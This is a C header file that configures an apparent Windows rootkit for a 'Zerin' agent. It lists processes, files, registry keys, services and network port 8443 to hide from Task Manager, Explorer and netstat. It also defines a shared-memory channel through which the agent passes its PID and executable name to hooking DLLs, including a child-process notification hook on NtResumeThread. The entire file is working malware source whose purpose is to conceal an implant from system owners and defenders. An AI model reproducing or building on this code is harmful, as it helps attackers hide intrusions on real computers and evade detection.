#ifndef ZERIN_RK_CONFIG_H
#define ZERIN_RK_CONFIG_H

#include <windows.h>

// Process names to hide from Task Manager, tasklist, etc.
static const wchar_t *HIDE_PROCESSES[] = { L"zerin.exe", L"ZerinUpdate.exe", NULL };

// File/directory names to hide from Explorer, dir, etc.
static const wchar_t *HIDE_FILES[] = { L"zerin.exe", L"ZerinUpdate.exe", NULL };

// Registry value names to hide
static const wchar_t *HIDE_REG_VALUES[] = { L"ZerinUpdate", NULL };

// Registry subkey names to hide
static const wchar_t *HIDE_REG_KEYS[] = { L"ZerinMaintenance", L"ZerinSvc", NULL };

// TCP ports to hide from netstat (local or remote)
static const unsigned short HIDE_TCP_PORTS[] = { 8443, 0 };

// UDP ports to hide from netstat
static const unsigned short HIDE_UDP_PORTS[] = { 8443, 0 };

// Service names/display names to hide
static const wchar_t *HIDE_SERVICES[] = { L"ZerinSvc", L"Zerin Maintenance Service", NULL };

// Shared memory IPC for NtResumeThread child-process notification
#define RK_SHM_NAME   L"Local\\ZerinRkShm"
#define RK_EVT_NAME   L"Local\\ZerinRkEvt"
#define RK_SHM_RING_SIZE 256

typedef struct _RK_SHM {
    volatile LONG write_idx;              // next write slot (atomic, lock-free)
    volatile LONG read_idx;               // next read slot (agent-side only)
    DWORD pids[RK_SHM_RING_SIZE];        // ring buffer of child PIDs
    // Dynamic hiding config (written by agent, read by DLL hooks)
    volatile DWORD  hide_pid;             // agent's own PID (0 = not set)
    wchar_t         hide_exe_name[260];   // agent's exe filename (just filename, not path)
} RK_SHM, *PRK_SHM;

// Helper: check if a wide string matches any entry in a null-terminated array (case-insensitive filename match)
static inline BOOL rk_match_name(const wchar_t *name, const wchar_t *const *list) {
    if (!name || !name[0]) return FALSE;
    for (int i = 0; list[i] != NULL; i++) {
        if (_wcsicmp(name, list[i]) == 0) return TRUE;
    }
    return FALSE;
}

// Helper: check if a path ends with any hidden filename
static inline BOOL rk_match_path(const wchar_t *path, const wchar_t *const *list) {
    if (!path || !path[0]) return FALSE;
    // Find last backslash
    const wchar_t *fname = path;
    const wchar_t *p = path;
    while (*p) {
        if (*p == L'\\' || *p == L'/') fname = p + 1;
        p++;
    }
    return rk_match_name(fname, list);
}

// Helper: check if port is in hidden list
static inline BOOL rk_match_port(unsigned short port, const unsigned short *list) {
    if (port == 0) return FALSE;
    for (int i = 0; list[i] != 0; i++) {
        if (port == list[i]) return TRUE;
    }
    return FALSE;
}

#endif // ZERIN_RK_CONFIG_H
